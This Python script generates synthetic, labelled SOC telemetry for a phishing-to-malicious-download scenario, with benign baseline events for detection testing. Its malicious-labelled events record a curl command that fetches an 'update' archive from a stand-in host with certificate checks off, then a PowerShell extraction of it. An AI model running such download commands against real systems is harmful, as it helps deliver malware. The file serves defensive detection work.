"""Generate synthetic SOC telemetry for detection validation."""

import json
from pathlib import Path
from datetime import datetime, timedelta, timezone
from collections import Counter
from uuid import uuid5, NAMESPACE_DNS

ROOT = Path(__file__).resolve().parents[2]
BASE = datetime(2025, 3, 7, 0, 0, tzinfo=timezone.utc)

events = {
    "email": [],
    "endpoint": [],
    "network": [],
    "identity": [],
}


def add_event(category, minute, hostname, label, **fields):
    sequence = len(events[category]) + 1
    event = {
        "schema_version": "1.0",
        "event_id": str(uuid5(
            NAMESPACE_DNS,
            f"enterprise-soc-ir001-{category}-{sequence}"
        )),
        "timestamp": (BASE + timedelta(minutes=minute)).isoformat(),
        "data_origin": "synthetic",
        "scenario": "IR-001",
        "category": category,
        "hostname": hostname,
        "ground_truth": label,
        **fields,
    }
    events[category].append(event)


# Suspicious email activity
add_event(
    "email", 0, "LAB-WS01", "malicious",
    event_type="email_delivery",
    sender="recruiter@example.net",
    recipient="employee@example.org",
    subject="Invitation: Crypto Trader Hiring Assessment",
    claimed_brand="Coinbase",
    sender_domain="example.net",
    url="https://recruitment-portal.invalid/invite/demo",
    spf="pass",
    dkim="pass",
    dmarc="pass",
    action="allowed",
)

# Browser navigation
add_event(
    "network", 21, "LAB-WS01", "malicious",
    event_type="http_request",
    src_ip="192.0.2.10",
    dest_ip="198.51.100.20",
    domain="recruitment-portal.invalid",
    url="https://recruitment-portal.invalid/invite/demo",
    action="allowed",
)

# Suspicious download behavior
add_event(
    "endpoint", 24, "LAB-WS01", "malicious",
    event_type="process_creation",
    process_name="curl.exe",
    parent_process="explorer.exe",
    command_line=(
        "curl.exe -k -o update.zip "
        "https://driver-update.invalid/update"
    ),
    user="labuser",
)

add_event(
    "network", 24, "LAB-WS01", "malicious",
    event_type="http_request",
    src_ip="192.0.2.10",
    dest_ip="198.51.100.30",
    domain="driver-update.invalid",
    url="https://driver-update.invalid/update",
    action="allowed",
)

# Archive extraction behavior
add_event(
    "endpoint", 25, "LAB-WS01", "malicious",
    event_type="process_creation",
    process_name="powershell.exe",
    parent_process="explorer.exe",
    command_line=(
        "powershell.exe -Command Expand-Archive "
        "-Force -Path update.zip -DestinationPath update"
    ),
    user="labuser",
)

# Benign email controls
for i in range(50):
    add_event(
        "email", i, "LAB-WS02", "benign",
        event_type="email_delivery",
        sender="notifications@example.org",
        recipient="employee@example.org",
        subject=f"Internal notification {i}",
        claimed_brand="Internal",
        sender_domain="example.org",
        url="https://portal.example.org/notifications",
        spf="pass",
        dkim="pass",
        dmarc="pass",
        action="allowed",
    )

# Benign network controls
for i in range(100):
    add_event(
        "network", i, "LAB-WS02", "benign",
        event_type="http_request",
        src_ip="192.0.2.11",
        dest_ip="203.0.113.10",
        domain="portal.example.org",
        url="https://portal.example.org/dashboard",
        action="allowed",
    )

# Benign endpoint controls
for i in range(100):
    add_event(
        "endpoint", i, "LAB-WS02", "benign",
        event_type="process_creation",
        process_name="chrome.exe",
        parent_process="explorer.exe",
        command_line="chrome.exe",
        user="labuser",
    )

# Legitimate administrative use of curl
add_event(
    "endpoint", 24, "LAB-WS03", "benign",
    event_type="process_creation",
    process_name="curl.exe",
    parent_process="cmd.exe",
    command_line="curl.exe https://updates.example.org/package.zip",
    user="administrator",
)

# Legitimate PowerShell archive extraction
add_event(
    "endpoint", 25, "LAB-WS03", "benign",
    event_type="process_creation",
    process_name="powershell.exe",
    parent_process="cmd.exe",
    command_line=(
        "powershell.exe -Command Expand-Archive "
        "-Path backup.zip -DestinationPath backup"
    ),
    user="administrator",
)

# Benign identity baseline
for i in range(50):
    add_event(
        "identity", i, "LAB-WS02", "benign",
        event_type="authentication",
        user="labuser",
        src_ip="192.0.2.11",
        action="success",
    )

# Export newline-delimited JSON
total = 0
labels = Counter()

for category, records in events.items():
    directory = ROOT / "sample-data" / category
    directory.mkdir(parents=True, exist_ok=True)
    output = directory / "ir001.jsonl"

    with output.open("w", encoding="utf-8") as file:
        for event in records:
            file.write(json.dumps(event) + "\n")
            labels[event["ground_truth"]] += 1

    total += len(records)
    print(f"[OK] {category}: {len(records)} events")

print(f"\nTotal events: {total}")
print(f"Malicious events: {labels['malicious']}")
print(f"Benign events: {labels['benign']}")
print("Telemetry generation complete.")
